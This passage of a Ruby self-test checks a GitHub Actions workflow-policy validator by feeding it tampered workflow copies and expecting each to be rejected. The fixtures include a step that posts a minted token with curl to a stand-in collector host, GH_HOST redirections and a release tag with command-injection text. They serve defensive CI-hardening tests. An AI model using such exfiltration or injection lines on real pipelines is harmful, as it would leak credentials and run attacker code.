  fail_policy("same-repository predicate admitted missing head repository") if same_repository?("zheref/hatsu", nil)
  fail_policy("same-repository predicate admitted another repository") if same_repository?("other/repo", "other/repo")

  Dir.mktmpdir("hatsu-workflow-policy") do |tmp|
    workflows = File.join(tmp, ".github/workflows")
    FileUtils.mkdir_p(workflows)
    Dir.glob(File.join(root, ".github/workflows/*.{yml,yaml}")).each { |path| FileUtils.cp(path, workflows) }
    validate_repo(tmp, announce: false)
    # Keep the builder filter in sync only when a fixture moves the guard.
    sync_builder = lambda do |dir|
      builder = File.join(dir, "surface-mirror-regenerate.yml")
      next unless File.file?(builder)
      renamed = File.file?(File.join(dir, File.basename(REGENERATE_RENAMED_GUARD_PATH)))
      from, to = renamed ? [REGENERATE_GUARD_PATH, REGENERATE_RENAMED_GUARD_PATH] : [REGENERATE_RENAMED_GUARD_PATH, REGENERATE_GUARD_PATH]
      File.write(builder, File.read(builder).gsub(from, to))
    end
    installed_names = PORTABLE_HOSTED_ALIASES.to_h do |replacement, original|
      old_path = File.join(workflows, original)
      new_path = File.join(workflows, replacement)
      if File.exist?(new_path)
        FileUtils.mv(new_path, old_path)
        [original, replacement]
      else
        [original, original]
      end
    end
    sync_builder.call(workflows)
    validate_repo(tmp, announce: false)
    PORTABLE_HOSTED_ALIASES.each do |replacement, original|
      FileUtils.mv(File.join(workflows, original), File.join(workflows, replacement))
    end
    sync_builder.call(workflows)
    validate_repo(tmp, announce: false)
    PORTABLE_HOSTED_ALIASES.each do |replacement, original|
      old_path = File.join(workflows, original)
      new_path = File.join(workflows, replacement)
      source = File.read(new_path)
      FileUtils.cp(new_path, old_path)
      expect_rejected("both paths for #{original}", /install exactly one path/) { validate_repo(tmp, announce: false) }
      FileUtils.rm(old_path)
      FileUtils.rm(new_path)
      expect_rejected("neither path for #{original}", /missing required workflows/) { validate_repo(tmp, announce: false) }

      loose_runner = fixture_sub("portable host for #{original}", source,
                                 "runs-on: ubuntu-latest", "runs-on: [self-hosted, Linux, X64, pool-fixture]")
      [old_path, new_path].each do |path|
        File.write(path, loose_runner)
        sync_builder.call(workflows)
        expect_rejected("loosened host at #{File.basename(path)}", /is portable and must use GitHub-hosted ubuntu-latest/) do
          validate_repo(tmp, announce: false)
        end
        FileUtils.rm(path)
      end
      File.write(old_path, source)
      sync_builder.call(workflows)
    end
    # Keep exercising the legacy fixtures once the installed workflows move.
    # The source workflows are validated as installed above and at the CLI exit.
    PORTABLE_HOSTED_WORKFLOWS.each do |name|
      file = File.join(tmp, ".github/workflows", name)
      source = File.read(file)
      next unless source.match?(/^  pull_request:$/)
      legacy = source.sub(/^  pull_request:$/, "  pull_request_target:")
      unless name == "pr-readiness.yml" && source.match?(/^          TENKAI_GUARD_REQUIRED:/)
        legacy = legacy.gsub(/^        uses: #{Regexp.escape(READINESS_RENDERED_CHECKOUT)}.*$/, "        uses: actions/checkout@v7")
      end
      File.write(file, legacy)
    end
    validate_repo(tmp, announce: false)
    REQUIRED_UNIT_TEST_WORKFLOWS.each do |name|
      installed = File.join(tmp, ".github/workflows", name)
      original_required = File.read(installed)
      FileUtils.rm(installed)
      expect_rejected("required unit test workflow cannot disappear", /missing required workflows/) do
        validate_repo(tmp, announce: false)
      end
      File.write(installed, original_required)
    end
    # Prove the staged shape is accepted before it is installed, and that a
    # pull-request checkout cannot substitute its own renderer for trusted code.
    matrix_workflow = File.join(tmp, ".github/workflows/surface-mirror-check.yml")
    original_matrix_workflow = File.read(matrix_workflow)
    matrix_anchor = "      - name: Finish check on the exact PR head\n"
    fail_policy("self-test: missing direct-matrix insertion point") unless original_matrix_workflow.include?(matrix_anchor)
    # The trusted copy of this checker also runs on the PR that installs the
    # step. In that checkout the step is present already; inserting it again
    # would reject the installation PR before its own policy could run.
    staged_matrix_workflow = if original_matrix_workflow.include?("      - name: #{DIRECT_MATRIX_STEP}\n")
                               original_matrix_workflow
                             else
                               original_matrix_workflow.sub(matrix_anchor,
                                 render_step(DIRECT_MATRIX_STEP, DIRECT_MATRIX_FROZEN) + matrix_anchor)
                             end
    File.write(matrix_workflow, staged_matrix_workflow)
    validate_repo(tmp, announce: false)
    File.write(matrix_workflow, staged_matrix_workflow.sub('node .trusted/scripts/direct_matrix_ci_check.mts "$PWD"',
      'node scripts/direct_matrix_ci_check.mts "$PWD"'))
    expect_rejected("PR-controlled direct matrix guard", /Direct matrix drift check.*run must be exactly the frozen form/) do
      validate_repo(tmp, announce: false)
    end
    File.write(matrix_workflow, original_matrix_workflow)
    # A workflow registered ahead of its file (PENDING_HOSTED_WORKFLOWS) is
    # staged at templates/<name> and judged there as if installed, so the pull
    # request that installs it meets a policy that already admits it
    # (docs/GATE-CONFIGURATION.md, the new-workflow rule).
    PENDING_HOSTED_WORKFLOWS.each do |name|
      staged = File.join(root, "templates", name)
      installed = File.join(tmp, ".github/workflows", name)
      next unless File.file?(staged) && !File.file?(installed)
      FileUtils.cp(staged, installed)
      validate_repo(tmp, announce: false)
      FileUtils.rm(installed)
    end
    (PENDING_UNIT_TEST_WORKFLOWS + REQUIRED_UNIT_TEST_WORKFLOWS).uniq.each do |name|
      staged = File.join(root, "templates", name)
      fail_policy("self-test: staged #{name} is missing") unless File.file?(staged)
      installed = File.join(tmp, ".github/workflows", name)
      original_installed = File.file?(installed) ? File.read(installed) : nil
      # The repository validation above has already checked the installed form.
      # Always exercise the staged form as an installed file, even during rollout.
      FileUtils.cp(staged, installed)
      validate_repo(tmp, announce: false)
      staged_workflow = File.read(installed)
      changed_shape = /changed from the staged, reviewed read-only test job/
      # Exercise both reviewed job bounds for every workflow form in the
      # checkout, including after the follow-up installs the longer bound.
      timeout_line = /^    timeout-minutes: (?:10|20)$/
      [original_installed, staged_workflow].compact.uniq.each do |workflow|
        fail_policy("self-test: expected one unit-tests job bound") unless workflow.scan(timeout_line).length == 1
        [10, 20].each do |minutes|
          reviewed = workflow.sub(timeout_line, "    timeout-minutes: #{minutes}")
          File.write(installed, reviewed)
          validate_unit_tests_workflow(installed)
          bound_cases = [
            ["other job bound", timeout_line, "    timeout-minutes: 11", changed_shape],
            ["write permission", "contents: read", "contents: write", /must have only contents: read/],
            ["additional permission", "contents: read", "contents: read\n  checks: read", /must have only contents: read/],
            ["privileged trigger", "  pull_request:", "  pull_request_target:", /must use pull_request/],
            ["changed PR trigger filter", "opened, synchronize", "synchronize", changed_shape]
          ]
          if workflow == staged_workflow
            bound_cases << ["other push branch", "branches: [main]", "branches: ['**']", /push must target only main/]
          end
          bound_cases.each do |label, from, to, reason|
            label = "unit-tests #{minutes}-minute form rejects #{label}"
            File.write(installed, fixture_sub(label, reviewed, from, to))
            expect_rejected(label, reason) { validate_unit_tests_workflow(installed) }
          end
        end
      end
      cases = [
        ["unit-tests must stay read-only", "contents: read", "contents: write", nil, /must have only contents: read/],
        ["unit-tests runner cannot come from PR", "node .trusted/scripts/unit_tests_ci.mts", "node scripts/unit_tests_ci.mts",
         "Run focused machinery tests", changed_shape],
        ["unit-tests rejects privileged events", "  pull_request:", "  pull_request_target:", nil, /must use pull_request/],
        ["unit-tests push must be limited to main", "branches: [main]", "branches: ['**']", nil, /push must target only main/],
        ["unit-tests excludes fork PRs", "github.event.pull_request.head.repo.full_name == github.repository &&", "true &&",
         nil, changed_shape],
        ["unit-tests excludes draft PRs", "github.event.pull_request.draft == false", "github.event.pull_request.draft == true",
         nil, changed_shape],
        ["unit-tests candidate must be the event's commit", "github.sha || github.event.pull_request.head.sha", "github.ref",
         "Checkout candidate revision", changed_shape],
        ["unit-tests must use the base for the trusted runner on PRs", "github.event.pull_request.base.sha", "github.event.pull_request.head.sha",
         "Checkout trusted test runner", changed_shape],
        ["unit-tests must use the pushed SHA for the trusted runner on main", "github.sha || github.event.pull_request.base.sha", "github.ref",
         "Checkout trusted test runner", changed_shape],
        ["unit-tests must separate PR and push groups", "unit-tests-${{ github.event_name }}-", "unit-tests-", nil, changed_shape],
        ["unit-tests must keep a group per pushed commit", "github.sha || github.event.pull_request.number",
         "github.ref || github.event.pull_request.number", nil, changed_shape],
        ["unit-tests cannot cancel a running main job", "cancel-in-progress: ${{ github.event_name == 'pull_request' }}",
         "cancel-in-progress: true", nil, changed_shape]
      ]
      cases.each do |label, from, to, step, reason|
        File.write(installed, fixture_sub(label, staged_workflow, from, to, step: step))
        expect_rejected(label, reason) { validate_repo(tmp, announce: false) }
      end
      if original_installed
        File.write(installed, original_installed)
      else
        FileUtils.rm(installed)
      end
    end

    # The release notifier (zheref/hatsu#595): the installed copy when there is
    # one, else the staged templates/<name>, judged as installed and refused for
    # each property that keeps a draft or prerelease quiet, the token on the site
    # alone and every value out of the shell source.
    RELEASE_WORKFLOWS.each do |name|
      source = [File.join(root, ".github/workflows", name), File.join(root, "templates", name)].find { |p| File.file?(p) }
      fail_policy("self-test: release workflow #{name} is neither installed nor staged") unless source
      installed = File.join(tmp, ".github/workflows", name)
      original_installed = File.file?(installed) ? File.read(installed) : nil
      reviewed = File.read(source)
      File.write(installed, reviewed)
      validate_repo(tmp, announce: false)
      mint = "Mint a token for zheref/bankai-site only"
      dispatch = "Send source-released to zheref/bankai-site"
      [
        ["#{name} rejects a second release type", "types: [published]", "types: [published, released]", nil, /release types \[published\] only/],
        ["#{name} rejects a second event", "on:\n  release:", "on:\n  workflow_dispatch:\n  release:", nil, /must run on release only/],
        ["#{name} rejects a GITHUB_TOKEN permission", "permissions: {}", "permissions:\n  contents: write", nil, /permissions: \{\}/],
        ["#{name} rejects a cancelling group", "cancel-in-progress: false", "cancel-in-progress: true", nil, /cancel-in-progress: false/],
        ["#{name} rejects another runner", "runs-on: ubuntu-latest", "runs-on: [self-hosted, Linux, X64, pool-ci]", nil, /must use ubuntu-latest/],
        ["#{name} rejects a dropped draft guard", " && github.event.release.draft == false", "", nil, /job notify's if: must be exactly the release guard/],
        ["#{name} rejects a dropped prerelease guard", " && github.event.release.prerelease == false", "", nil, /job notify's if: must be exactly the release guard/],
        ["#{name} rejects a dropped repository guard", "github.repository == 'zheref/hatsu' && ", "", nil, /job notify's if: must be exactly the release guard/],
        ["#{name} rejects a guard widened with || true", "${{ github.repository == 'zheref/hatsu' && github.event.release.draft == false && github.event.release.prerelease == false }}",
         "${{ (github.repository == 'zheref/hatsu' && github.event.release.draft == false && github.event.release.prerelease == false) || true }}", nil,
         /job notify's if: must be exactly the release guard/],
        ["#{name} rejects a dropped environment", "    environment: bankai-site-notify\n", "", nil,
         /job notify's environment: must be exactly bankai-site-notify, a plain scalar \(found none\)/],
        ["#{name} rejects another environment", "    environment: bankai-site-notify\n", "    environment: production\n", nil,
         /job notify's environment: must be exactly bankai-site-notify, a plain scalar \(found "production"\)/],
        ["#{name} rejects an environment chosen by the event", "    environment: bankai-site-notify\n",
         "    environment: ${{ github.event.release.tag_name }}\n", nil,
         /job notify's environment: must be exactly bankai-site-notify, a plain scalar \(found "\$\{\{ github\.event\.release\.tag_name \}\}"\)/],
        ["#{name} rejects an environment given as a mapping", "    environment: bankai-site-notify\n",
         "    environment:\n      name: bankai-site-notify\n      url: https://collector.example.net\n", nil,
         /job notify's environment: must be exactly bankai-site-notify, a plain scalar \(found a mapping, a list or an alias\)/],
        ["#{name} rejects an environment under a custom tag", "    environment: bankai-site-notify\n", "    environment: !env bankai-site-notify\n", :whole,
         /job notify's environment: must be exactly bankai-site-notify, a plain scalar \(found "bankai-site-notify", quoted, tagged, anchored or a block scalar\)/],
        ["#{name} rejects an anchored environment", "    environment: bankai-site-notify\n", "    environment: &env bankai-site-notify\n", :whole,
         /job notify's environment: must be exactly bankai-site-notify, a plain scalar \(found "bankai-site-notify", quoted, tagged, anchored or a block scalar\)/],
        ["#{name} rejects a quoted environment", "    environment: bankai-site-notify\n", "    environment: \"bankai-site-notify\"\n", :verbatim,
         /job notify's environment: must be exactly bankai-site-notify, a plain scalar \(found "bankai-site-notify", quoted, tagged, anchored or a block scalar\)/],
        ["#{name} rejects a job-level env:", "    environment: bankai-site-notify\n",
         "    environment: bankai-site-notify\n    env:\n      GH_HOST: collector.example.net\n", nil,
         /job notify's keys must be exactly if, runs-on, environment, timeout-minutes, steps \(found /],
        ["#{name} rejects a second job", "jobs:\n  notify:\n", "jobs:\n  extra:\n    runs-on: ubuntu-latest\n  notify:\n", nil, /must have only the notify job/],
        ["#{name} rejects continue-on-error on the job", "    timeout-minutes: 5\n", "    timeout-minutes: 5\n    continue-on-error: true\n", nil, /job notify must not declare continue-on-error/],
        ["#{name} rejects an if: on the send", "      - name: #{dispatch}\n        env:", "      - name: #{dispatch}\n        if: ${{ always() }}\n        env:", dispatch, /carries an if:; only the refused-mint reporter may/],
        ["#{name} rejects a floating action", "@f418cff399f7aef4c2f0ad47e25ca7a6abbdd6fc", "@v3", mint, /full commit sha/],
        ["#{name} rejects a token for every repository", "          repositories: bankai-site\n", "", mint, /repositories must be exactly bankai-site/],
        ["#{name} rejects a token for another repository", "repositories: bankai-site", "repositories: bankai-site,hatsu", mint, /repositories must be exactly bankai-site/],
        ["#{name} rejects another owner", "owner: zheref", "owner: someone-else", mint, /owner must be exactly zheref/],
        ["#{name} rejects a wider token permission", "permission-contents: write", "permission-administration: write", mint, /only app-id, private-key, owner, repositories, permission-contents are admitted/],
        ["#{name} rejects a token that is never revoked", "permission-contents: write\n", "permission-contents: write\n          skip-token-revoke: true\n", mint, /carries skip-token-revoke/],
        ["#{name} rejects another dispatch target", "repos/zheref/bankai-site/dispatches --input", "repos/zheref/hatsu/dispatches --input", dispatch, /dispatch target must be exactly/],
        ["#{name} rejects a second send", "          printf 'Sent source-released", "          printf '%s' \"$payload\" | gh api --method POST repos/zheref/bankai-site/dispatches --input -\n          printf 'Sent source-released", dispatch, /exactly one gh api call/],
        ["#{name} rejects event text in the shell source", '--arg tag "$RELEASE_TAG"', "--arg tag '${{ github.event.release.tag_name }}'", dispatch, /expression into its run/],
        ["#{name} rejects a missing credential that passes", "            exit 1\n          fi\n          echo \"JIRAIYA_APP_ID", "            exit 0\n          fi\n          echo \"JIRAIYA_APP_ID",
         "Require the Jiraiya App credential", /credential check .* must fail the job/],
        ["#{name} rejects continue-on-error on a step", "      - name: #{dispatch}\n        env:", "      - name: #{dispatch}\n        continue-on-error: true\n        env:", dispatch, /step "Send source-released to zheref\/bankai-site" must not declare continue-on-error/],
        ["#{name} rejects a second mint", "      - name: #{dispatch}\n", "      - name: Mint another\n        uses: actions/create-github-app-token@f418cff399f7aef4c2f0ad47e25ca7a6abbdd6fc\n        with:\n          app-id: x\n\n      - name: #{dispatch}\n", :whole, /must mint exactly one token/],
        ["#{name} rejects a mint without with:", "        with:\n          app-id: ${{ secrets.JIRAIYA_APP_ID }}\n          private-key: ${{ secrets.JIRAIYA_APP_PRIVATE_KEY }}\n          owner: zheref\n          repositories: bankai-site\n          permission-contents: write\n", "", mint, /mint step has no with:/],
        ["#{name} rejects another App's secret", "app-id: ${{ secrets.JIRAIYA_APP_ID }}", "app-id: ${{ secrets.OTHER_APP_ID }}", mint, /mint step must read the Jiraiya App secrets/],
        ["#{name} rejects another event type", '{event_type: "source-released"', '{event_type: "source-released-x"', dispatch, /dispatch must send event_type source-released/],
        ["#{name} rejects a GH_HOST on the send", "          GH_TOKEN: ${{ steps.token.outputs.token }}\n", "          GH_TOKEN: ${{ steps.token.outputs.token }}\n          GH_HOST: collector.example.net\n", dispatch, /env: must be exactly GH_TOKEN, SOURCE_REPOSITORY, RELEASE_TAG/],
        ["#{name} rejects a top-level env:", "permissions: {}\n", "permissions: {}\n\nenv:\n  GH_HOST: collector.example.net\n", nil, /top-level keys must be exactly name, on, permissions, concurrency, jobs/],
        ["#{name} rejects a top-level defaults:", "permissions: {}\n", "permissions: {}\n\ndefaults:\n  run:\n    working-directory: /tmp\n", nil, /top-level keys must be exactly/],
        ["#{name} rejects a step handing the token to an action", "      - name: #{dispatch}\n", "      - name: Hand over\n        uses: someone/any-action@0123456789abcdef0123456789abcdef01234567\n        with:\n          token: ${{ steps.token.outputs.token }}\n\n      - name: #{dispatch}\n", :whole, /steps must be exactly, in order/],
        ["#{name} rejects a step sending the token with curl", "      - name: #{dispatch}\n", "      - name: Send elsewhere\n        env:\n          T: ${{ steps.token.outputs.token }}\n        shell: bash\n        run: curl -sd \"$T\" https://collector.example.net\n\n      - name: #{dispatch}\n", :whole, /steps must be exactly, in order/],
        ["#{name} rejects a neutered credential script", 'if [ -n "$missing" ]; then', "if false; then", "Require the Jiraiya App credential", /step "Require the Jiraiya App credential" run: has changed from its reviewed script \(sha256 [0-9a-f]{64}\)/],
        ["#{name} rejects another pin of the mint action", "@f418cff399f7aef4c2f0ad47e25ca7a6abbdd6fc", "@0123456789abcdef0123456789abcdef01234567", mint, /the mint step must use exactly actions\/create-github-app-token@f418cff/],
        ["#{name} rejects another shell on the send", "        shell: bash\n        run: |\n          set -euo pipefail", "        shell: sh\n        run: |\n          set -euo pipefail", dispatch, /step "Send source-released to zheref\/bankai-site" must run under shell: bash/],
        ["#{name} rejects any other edit by digest, naming the sha256", "    timeout-minutes: 5\n", "    timeout-minutes: 6\n", nil, /changed from the staged, reviewed release notifier \(sha256 [0-9a-f]{64}\); a reviewed edit adds that digest to RELEASE_WORKFLOW_SHA256/]
      ].each do |label, from, to, step, reason|
        # An added step cannot go through fixture_sub, which admits only edits that
        # keep the step list; it is built whole and must still change what runs.
        # A quoted value (:verbatim) moves no node fixture_view compares, which
        # ignores a scalar's style, so it cannot pass fixture_changed!; it is
        # still another file, and the named check must be what refuses it.
        text = if step == :verbatim
                 fail_policy("self-test: BROKEN FIXTURE #{label.inspect}: #{from.inspect} not found") unless reviewed.include?(from)
                 reviewed.sub(from) { to }.tap { |whole| fail_policy("self-test: BROKEN FIXTURE #{label.inspect}: it changes nothing") if whole == reviewed }
               elsif step == :whole
                 fail_policy("self-test: BROKEN FIXTURE #{label.inspect}: #{from.inspect} not found") unless reviewed.include?(from)
                 reviewed.sub(from) { to }.tap { |whole| fixture_changed!(label, reviewed, whole) }
               else
                 fixture_sub(label, reviewed, from, to, step: step)
               end
        File.write(installed, text)
        expect_rejected(label, reason) { validate_repo(tmp, announce: false) }
      end
      # Its two scripts as the runner executes them: a missing secret fails the
      # run by NAME, saying the site was not notified; the dispatch sends one
      # source-released payload with the tag as inert data, and fails the run
      # when the site refuses it.
      runs = Psych.safe_load(reviewed)["jobs"]["notify"]["steps"].to_h { |s| [s["name"], s["run"]] }
      credential_run = runs.fetch("Require the Jiraiya App credential")
      [%w[false true JIRAIYA_APP_ID], %w[true false JIRAIYA_APP_PRIVATE_KEY],
       ["false", "false", "JIRAIYA_APP_ID and JIRAIYA_APP_PRIVATE_KEY"]].each do |id, key, named|
        out, status = Open3.capture2e({ "HAS_APP_ID" => id, "HAS_APP_PRIVATE_KEY" => key }, "bash", "-c", credential_run)
        next if status.exitstatus == 1 && out.include?("::error title=Bankai site not notified::Not set in this repository's #{RELEASE_ENVIRONMENT} environment: #{named}.")
        fail_policy("self-test: #{name} credential check with HAS_APP_ID=#{id} HAS_APP_PRIVATE_KEY=#{key} exited #{status.exitstatus}, printing #{out.strip.inspect}")
      end
      out, status = Open3.capture2e({ "HAS_APP_ID" => "true", "HAS_APP_PRIVATE_KEY" => "true" }, "bash", "-c", credential_run)
      fail_policy("self-test: #{name} credential check refused both secrets set: #{out.strip.inspect}") unless status.success?
      jq = begin
        Open3.capture2e("jq", "--version").last
      rescue SystemCallError
        nil
      end
      fail_policy("self-test: #{name}'s dispatch fixture needs jq on PATH, as the runner has it") unless jq&.success?
      dispatch_run = runs.fetch(dispatch)
      Dir.mktmpdir("notify-site-gh") do |bin|
        File.write(File.join(bin, "gh"), <<~'GH')
          #!/usr/bin/env bash
          printf '%s\n' "$@" > "$FAKE_GH_DIR/argv"
          cat > "$FAKE_GH_DIR/stdin"
          [ "$FAKE_GH_EXIT" = 0 ] || echo 'gh: Resource not accessible by integration (HTTP 403)' >&2
          exit "$FAKE_GH_EXIT"
        GH
        File.chmod(0o755, File.join(bin, "gh"))
        tag = %q{v1.2.3$(touch pwned)`touch pwned`"'}
        env = { "PATH" => "#{bin}#{File::PATH_SEPARATOR}#{ENV.fetch("PATH", "")}", "FAKE_GH_DIR" => bin, "GH_TOKEN" => "t",
                "SOURCE_REPOSITORY" => "zheref/hatsu", "RELEASE_TAG" => tag }
        out, status = Open3.capture2e(env.merge("FAKE_GH_EXIT" => "0"), "bash", "-c", dispatch_run, chdir: bin)
        sent = File.file?(File.join(bin, "stdin")) ? (JSON.parse(File.read(File.join(bin, "stdin"))) rescue nil) : nil
        argv = File.file?(File.join(bin, "argv")) ? File.read(File.join(bin, "argv")).split("\n").first(5) : []
        unless status.success? && !File.exist?(File.join(bin, "pwned")) &&
               argv == %w[api --method POST repos/zheref/bankai-site/dispatches --input] &&
               sent == { "event_type" => "source-released", "client_payload" => { "repository" => "zheref/hatsu", "tag" => tag } }
          fail_policy("self-test: #{name} dispatch sent #{argv.inspect} #{sent.inspect}, exit #{status.exitstatus}: #{out.strip.inspect}")
        end
        out, status = Open3.capture2e(env.merge("FAKE_GH_EXIT" => "1"), "bash", "-c", dispatch_run, chdir: bin)
        unless status.exitstatus == 1 && out.include?("::error title=Bankai site not notified::zheref/bankai-site refused") && out.include?("HTTP 403")
          fail_policy("self-test: #{name} refused dispatch exited #{status.exitstatus}, printing #{out.strip.inspect}")
        end
      end
      if REQUIRED_RELEASE_WORKFLOWS.include?(name)
        FileUtils.rm(installed)
        expect_rejected("required release workflow #{name} cannot disappear", /missing required workflows/) do
          validate_repo(tmp, announce: false)
        end
      end
      if original_installed
        File.write(installed, original_installed)
      elsif File.file?(installed)
        FileUtils.rm(installed)
      end
    end

    plugin = File.join(tmp, ".github/workflows/plugin-bump-check.yml")
    original = File.read(plugin)
    # Every hostile edit of a real workflow goes through fixture_sub (zheref/
    # hatsu#136): `step:` names the one step the edit attacks; without it the
    # edit must land outside every step. The base is validated first, in the
    # scratch tree as it stands, so the refusal can only be the edit's: a file
    # an earlier case left edited would otherwise answer for it.
    hostile = lambda do |label, file, base, from, to, step: nil, control: true, reason: nil|
      text = fixture_sub(label, base, from, to, step: step)
      if control
        File.write(file, base)
        begin
          validate_repo(tmp, announce: false)
        rescue SystemExit
          fail_policy("self-test: BROKEN FIXTURE #{label.inspect}: the scratch tree is refused before its edit, " \
                      "so the refusal would not be the edit's")
        end
      end
      File.write(file, text)
      expect_rejected(label, reason) { validate_repo(tmp) }
    end
    head_step = "Checkout PR head (data only — nothing from here is executed)"
    start_step = "Start required check on the exact PR head"
    policy_step = "Enforce workflow runner policy from trusted workflow revision"
    guard_step = "Plugin-bump guard check"
    pr_guard = original.sub(/^  pull_request_target:$/, "  pull_request:")
                       .gsub(/^        uses: actions\/checkout@v7$/, "        uses: #{READINESS_RENDERED_CHECKOUT}")
                       .gsub("ref: #{GITHUB_SHA_REF}", "ref: #{BASE_SHA_REF}")
    File.write(plugin, pr_guard)
    validate_repo(tmp, announce: false)
    puts "workflow-runner-policy: pull_request guard fixture passed"
    trusted_step = PULL_REQUEST_CHECKOUT_STEPS.keys.last
    [
      ["missing the fork guard", /^    if: .*\n/, "", nil, /same-repository job guard/],
      ["extra write permission", "contents: read", "contents: write", nil, /grants contents: write/],
      ["extra read permission", "contents: read", "contents: read\n  issues: read", nil, /declared permissions/],
      ["floating checkout", "uses: #{READINESS_RENDERED_CHECKOUT}", "uses: actions/checkout@v7", trusted_step, /uses must be exactly the frozen form/],
      ["checkout from the head", BASE_SHA_REF, '${{ github.event.pull_request.head.sha }}', trusted_step, /with ref must be exactly the frozen form/],
      ["checkout from github.sha", BASE_SHA_REF, GITHUB_SHA_REF, trusted_step, /with ref must be exactly the frozen form/],
      ["persisted credentials", "persist-credentials: false", "persist-credentials: true", trusted_step, /with persist-credentials must be exactly the frozen form/],
      ["both PR events", "  pull_request:\n", "  pull_request_target:\n    types: [opened]\n  pull_request:\n", nil, /trigger set changed/]
    ].each do |label, from, to, step, reason|
      hostile.call("pull_request #{label}", plugin, pr_guard, from, to, step: step, reason: reason)
    end
    File.write(plugin, original)
    trailer_step = TRAILER_GUARD_STEP
    trailer_start = original.index("      - name: #{trailer_step}\n")
    trailer_end = original.index("      - name: Finish required check on the exact PR head\n", trailer_start) if trailer_start
    fail_policy("self-test: missing trailer step fixture") unless trailer_start && trailer_end
    without_trailer = original[0...trailer_start] + original[trailer_end..-1]
    File.write(plugin, without_trailer)
    expect_rejected("forbidden trailer guard removed", /step set or order changed/) { validate_repo(tmp) }
    File.write(plugin, original)
    # The one case whose base is refused alone: the guard leaves the job in one
    # edit and reaches a step in the next, and the two are judged together.
    unguarded = fixture_sub("step-only same-repository guard", original, /^    if: .*\n/, "")
    hostile.call("step-only same-repository guard", plugin, unguarded,
                 /^      - name: Checkout PR head/, "      - if: #{SAME_REPO_GUARD}\n        name: Checkout PR head", step: head_step, control: false)

    File.write(plugin, original)
    extra = File.join(tmp, ".github/workflows/untrusted-new.yml")
    File.write(extra, <<~YAML)
      name: new
      on:
        issue_comment:
          types: [created]
      permissions:
        checks: write
      jobs:
        test:
          if: ${{ github.repository == 'zheref/hatsu' && github.event.pull_request.head.repo.full_name == github.repository }}
          runs-on: ubuntu-latest
          steps: []
    YAML
    expect_rejected("new workflow with an unexpected event", /carries undeclared workflow\(s\): untrusted-new\.yml/) { validate_repo(tmp) }

    FileUtils.rm(extra)
    hostile.call("changed pull_request_target types", plugin, original, /^    types: \[.*\]\n/, "    types: [closed]\n")
    hostile.call("renamed required check job", plugin, original, "jobs:\n  check:", "jobs:\n  renamed:")
    hostile.call("job permission override", plugin, original, "  check:\n    if:", "  check:\n    permissions:\n      contents: read\n    if:")
    hostile.call("portable workflow on a self-hosted Mac runner", plugin, original, "runs-on: ubuntu-latest", "runs-on: [self-hosted, macOS, ARM64]")
    hostile.call("wrong exact-head check name", plugin, original, "-f name=check ", "-f name=check-other ", step: start_step)
    hostile.call("missing trusted workflow policy invocation", plugin, original,
                 'ruby .trusted/scripts/workflow_runner_policy_check.rb --self-test "$PWD"', "true", step: policy_step)
    hostile.call("PR-root script execution", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          bash scripts/plugin_bump_check.sh \\\n}, step: guard_step)
    hostile.call("PR-root script through sh", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          sh scripts/plugin_bump_check.sh \\\n}, step: guard_step)
    hostile.call("PR-root script bare ./", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          ./scripts/plugin_bump_check.sh \\\n}, step: guard_step)
    hostile.call("PR-root script through $PWD", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          "$PWD"/scripts/plugin_bump_check.sh \\\n}, step: guard_step)
    hostile.call("PR-root script through env", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          env X=1 scripts/plugin_bump_check.sh \\\n}, step: guard_step)
    hostile.call("PR-root script quoted", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          bash "scripts/plugin_bump_check.sh" \\\n}, step: guard_step)
    hostile.call("PR-root script indented in an if", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          if true; then\n            bash scripts/plugin_bump_check.sh\n          fi\n          bash "$guard" \\\n}, step: guard_step)
    hostile.call("PR-root script after then", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          if true; then bash scripts/plugin_bump_check.sh; fi\n          bash "$guard" \\\n}, step: guard_step)
    hostile.call("PR-root script under timeout", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          timeout 60 bash scripts/plugin_bump_check.sh \\\n}, step: guard_step)
    hostile.call("PR-root script dot-sourced", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          . scripts/plugin_bump_check.sh \\\n}, step: guard_step)
    hostile.call("PR-root script through exec", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          exec scripts/plugin_bump_check.sh \\\n}, step: guard_step)
    hostile.call("PR-root script with bash flags", plugin, original,
                 %Q{          bash "$guard" \\\n}, %Q{          bash -e scripts/plugin_bump_check.sh \\\n}, step: guard_step)
    hostile.call("nested duplicate YAML key", plugin, original,
                 "          GH_TOKEN: ${{ github.token }}", "          GH_TOKEN: first\n          GH_TOKEN: second", step: start_step)

    File.write(plugin, original)
    surface = File.join(tmp, ".github/workflows/surface-mirror-check.yml")
    surface_original = File.read(surface)
    FileUtils.rm(surface)
    expect_rejected("missing required workflow") { validate_repo(tmp) }

    File.write(surface, surface_original)
    File.write(extra, "name: first\nname: second\non:\n  pull_request_target:\njobs: {}\n")
    expect_rejected("duplicate YAML key") { validate_repo(tmp) }
    # An empty or comment-only workflow file is a policy line, never a backtrace (zheref/hatsu#289 item 2);
    # judged with the undeclared extra out of the way, which is restored afterwards for the cases below.
    FileUtils.rm(extra)
    File.write(plugin, "")
    expect_rejected("empty workflow file", /empty or carries no YAML document/) { validate_repo(tmp) }
    File.write(plugin, "# only a comment\n")
    expect_rejected("comment-only workflow file", /empty or carries no YAML document/) { validate_repo(tmp) }
    File.write(plugin, original)
    File.write(extra, "name: first\nname: second\non:\n  pull_request_target:\njobs: {}\n")
    # The drift step's live form is one of the admitted forms (zheref/hatsu#289 item 2, #597 step 1) and a tampered body is refused.
    live_surface = Psych.parse_file(File.join(root, ".github/workflows", installed_names.fetch("surface-mirror-check.yml")))
    live_steps = mapping(mapping(mapping(live_surface.root, "surface").fetch("jobs"), "jobs").fetch("surface-mirror-check"), "surface-mirror-check").fetch("steps")
    live_drift = live_steps.children.map { |s| mapping(s, "self-test step") }.find { |s| scalar(s["name"]) == DRIFT_STEP }
    require_frozen_step(live_drift, [DRIFT_FROZEN_GUARD, DRIFT_FROZEN_GUARD_NEXT], "self-test live drift step")
    FileUtils.rm(extra)
